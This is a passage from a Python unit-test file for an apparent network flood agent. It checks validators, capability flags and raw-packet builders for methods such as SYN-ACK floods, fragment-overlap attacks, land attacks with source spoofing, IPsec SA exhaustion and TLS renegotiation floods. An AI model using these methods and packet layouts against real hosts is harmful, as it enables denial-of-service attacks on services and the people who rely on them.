            {"method": "tcp_frag_overlap", "target": "192.0.2.10:9", "options": {"ipv4": {"overlap_bytes": 64}}},
            {"method": "tcp_frag_overlap", "target": "192.0.2.10:9", "options": {"ipv4": {"overlap_bytes": 4}}},
            {"method": "tcp_frag_overlap", "target": "192.0.2.10:9", "options": {"ipv4": {"fragment_size": 8}}},
            {"method": "tcp_frag_overlap", "target": "192.0.2.10:9", "options": {"ipv4": {"fragment_count": 1}}},
            {"method": "tcp_frag_overlap", "target": "192.0.2.10:9", "options": {"ipv4": {"fragment_size": 1480, "overlap_bytes": 8, "fragment_count": 64}}},
            {"method": "icmp_fragment", "target": "192.0.2.10:9", "options": {"ipv4": {"fragment_size": 1001}}},
            {"method": "icmp_fragment", "target": "192.0.2.10:9", "options": {"ipv4": {"fragment_count": 65}}},
            {"method": "icmp_fragment", "target": "[2001:db8::1]:9", "options": {"ipv4": {}}},
        ]
        for i, item in enumerate(bad):
            with self.subTest(i=i), self.assertRaises(ValueError): agent._validate_ipv4_frag(item)
        for method in ("ip_fragment_flood", "tcp_frag_overlap", "icmp_fragment"):
            row = agent.META[method]
            self.assertEqual((row[2], row[3], row[4], row[6]), ("transport", "host_port", "packets", ["raw_socket", "raw_hdrincl"]))


class HTTP3CapabilityTests(unittest.TestCase):
    def test_dependency_driven_capabilities(self):
        row = agent.META["http3_request_flood"]
        self.assertEqual((row[2], row[3], row[4], row[6]), ("application", "url", "requests", ["http3", "tls"]))
        self.assertFalse(agent._method_available(row, {"http3": False, "tls": True}))
        self.assertTrue(agent._method_available(row, {"http3": True, "tls": True}))
        # The embedded implementation must be gated by optional dependency
        # detection, not advertised blindly.
        self.assertIsInstance(agent._http3_available(), bool)

    def test_status_without_unit_key(self):
        now = __import__("time").time()
        base = {"id": "job-test", "state": "running", "target": "http://127.0.0.1/", "started": now - 1, "ends": now + 5,
                "concurrency": 1, "rate_pps": 10, "sent": 2, "ok": 2, "err": 0, "bytes": 8, "active": 1}
        st = agent._status({"method": "http_get", **base})
        self.assertEqual(st["connections_active"], 0)
        st = agent._status({"method": "tcp_connect", **base})
        self.assertEqual(st["connections_active"], 1)


class AdvancedRawAndGRPCTests(unittest.TestCase):
    def test_tcp_control_and_options_builders(self):
        src = agent.ipaddress.IPv4Address("192.0.2.20").packed; dst = agent.ipaddress.IPv4Address("192.0.2.10").packed
        seg = agent._build_tcp_control_segment(src, dst, 40000, 80, 0x12, 0x11223344, 0x55667788, 64240, 1460, b"")
        self.assertEqual(len(seg), 24); self.assertEqual(seg[12:16], bytes([0x60, 0x12, 0xfa, 0xf0])); self.assertEqual(seg[20:24], bytes([2, 4, 0x05, 0xb4]))
        zero = bytearray(seg); zero[16:18] = b"\x00\x00"
        self.assertEqual(int.from_bytes(seg[16:18], "big"), agent._ipv4_tcp_checksum(src, dst, bytes(zero)))
        seg = agent._build_tcp_control_segment(src, dst, 40001, 443, 0x18, 1, 2, 0, 0, b"x")
        self.assertEqual(len(seg), 21); self.assertEqual((seg[12], seg[13]), (0x50, 0x18)); self.assertEqual(seg[14:16], b"\x00\x00"); self.assertEqual(seg[20:], b"x")
        full = agent._build_ipv4_udp(src, dst, 40000, 5000, b"hello", 0x4242)
        pkt = agent._build_ipv4_with_options(src, dst, 55, 0x4242, b"\x01" * 40, full[20:])
        self.assertEqual((len(pkt), pkt[0], pkt[8], pkt[9]), (73, 0x4f, 55, 17)); self.assertEqual(agent._icmp_checksum(pkt[:60]), 0); self.assertEqual(pkt[20:60], b"\x01" * 40); self.assertEqual(pkt[60:], full[20:])
        with self.assertRaises(ValueError): agent._build_ipv4_with_options(src, dst, 64, 1, b"\x01\x01\x01", b"")

    def test_advanced_raw_validation(self):
        valid = [
            {"method": "tcp_synack_flood", "target": "192.0.2.10:443", "options": {"tcp": {"window": 4096, "ttl": 50, "mss": 1400}, "ipv4": {"source": "192.0.2.20"}}},
            {"method": "tcp_persist_flood", "target": "192.0.2.10:443", "options": {"tcp": {"window": 0, "payload_size": 1, "persist_interval_ms": 20}}},
            {"method": "ip_option_flood", "target": "192.0.2.10:443", "options": {"ipv4": {"option_length": 40, "ttl": 52, "payload_size": 64}}},
            {"method": "land_attack", "target": "192.0.2.10:80", "options": {"land": {"port": 80, "ttl": 64, "window": 64240}}},
        ]
        for item in valid: agent._validate_advanced_raw(item)
        bad = [
            ("tcp_synack_flood", {"tcp": {"window": 0}}), ("tcp_synack_flood", {"tcp": {"mss": 70000}}),
            ("tcp_synack_flood", {"tcp": {"ttl": 0}}), ("tcp_persist_flood", {"tcp": {"payload_size": 1401}}),
            ("tcp_persist_flood", {"tcp": {"persist_interval_ms": -1}}), ("ip_option_flood", {"ipv4": {"option_length": 42}}),
            ("ip_option_flood", {"ipv4": {"option_length": 0}}), ("ip_option_flood", {"ipv4": {"source": "2001:db8::1"}}),
            ("land_attack", {"land": {"port": 70000}}), ("land_attack", {"land": {"window": 0}}),
        ]
        for method, options in bad:
            with self.subTest(method=method, options=options), self.assertRaises(ValueError):
                agent._validate_advanced_raw({"method": method, "target": "192.0.2.10:443", "options": options})
        for method in ("tcp_synack_flood", "tcp_persist_flood", "ip_option_flood", "land_attack"):
            self.assertEqual(agent.META[method][6][:2], ["raw_socket", "raw_hdrincl"])
        self.assertIn("source_spoof", agent.META["land_attack"][6])

    def test_ikev2_sa_init_builder(self):
        msg = agent._build_ikev2_sa_init(0x0102030405060708, "aes128-sha256")
        self.assertEqual(len(msg), 372)
        self.assertEqual(msg[:8].hex(), "0102030405060708"); self.assertEqual(msg[8:16], b"\x00" * 8)
        self.assertEqual(msg[16:28].hex(), "212022080000000000000174")
        self.assertEqual(msg[28:32], bytes([34, 0, 0, 44])); self.assertEqual(msg[32:39], bytes([0, 0, 0, 40, 1, 3, 4]))
        self.assertEqual(msg[39], 3)
        self.assertEqual(msg[44:56], bytes([3, 0, 0, 12, 1, 0, 0, 12, 0x80, 0x0e, 0, 128]))
        self.assertEqual(msg[56:64], bytes([3, 0, 0, 8, 3, 0, 0, 12])); self.assertEqual(msg[64:72], bytes([0, 0, 0, 8, 4, 0, 0, 5]))
        self.assertEqual(msg[72:80], bytes([40, 0, 1, 8, 0, 14, 0, 0])); self.assertEqual(msg[336:340], bytes([0, 0, 0, 36]))
        self.assertEqual(len(agent._build_ikev2_sa_init(1, "chacha20poly1305")), 360)
        self.assertEqual(len(agent._build_ikev2_sa_init(1, "aes256-sha256")), 372)
        self.assertEqual(agent._parse_spi_range("0x100-0x1ff"), (0x100, 0x1ff))
        for bad in ("0-10", "10-1", "abc", "1-xyz", "1-2-3"):
            with self.assertRaises(ValueError): agent._parse_spi_range(bad)
        for bad in ("3des", "bogus"):
            with self.assertRaises(ValueError): agent._build_ikev2_sa_init(1, bad)
        agent._validate_ipsec({"method": "ipsec_sa_exhaust", "target": "192.0.2.10:500", "options": {"ipsec": {"spi_range": "1-255"}}})

    def test_grpc_hpack_block_and_capability(self):
        block = agent._grpc_h2_block("example.test:443", "/svc/M", 300)
        self.assertEqual(block[:2], b"\x83\x87"); self.assertEqual(block[2], 0)
        self.assertIn(b"application/grpc", block); self.assertIn(b"x-rc-grpc-metadata", block)
        # Long HPACK string lengths use the multi-byte 7-bit-prefix encoding.
        self.assertIn(b"\x7f\xad\x01", block)
        row = agent.META["grpc_stream_flood"]
        self.assertEqual((row[2], row[4], row[6]), ("application", "streams", ["grpc", "http2", "tls"]))
        self.assertFalse(agent._method_available(row, {"grpc": False, "http2": True, "tls": True}))
        self.assertTrue(agent._method_available(row, {"grpc": True, "http2": True, "tls": True}))
        self.assertTrue(agent._runtime_caps()["grpc"])

    def test_tls_renegotiation_capability_and_validation(self):
        row = agent.META["tls_renegotiation_flood"]
        self.assertEqual((row[2], row[3], row[4], row[6]), ("tls", "host_port", "handshakes", ["tls_renegotiation"]))
        self.assertFalse(agent._method_available(row, {"tls_renegotiation": False}))
        self.assertTrue(agent._method_available(row, {"tls_renegotiation": True}))
        self.assertIsInstance(agent._tls_reneg_available(), bool)
        self.assertEqual(agent._validate_tls_reneg({"options": {"tls": {"reneg_per_conn": 5, "hold_seconds": 0}}}), (5, 0))
        for opts in ({"tls": {"reneg_per_conn": 0}}, {"tls": {"reneg_per_conn": 101}}, {"tls": {"hold_seconds": -1}}, {"tls": {"hold_seconds": 301}}):
            with self.assertRaises(ValueError): agent._validate_tls_reneg({"options": opts})


if __name__ == "__main__":
    unittest.main()
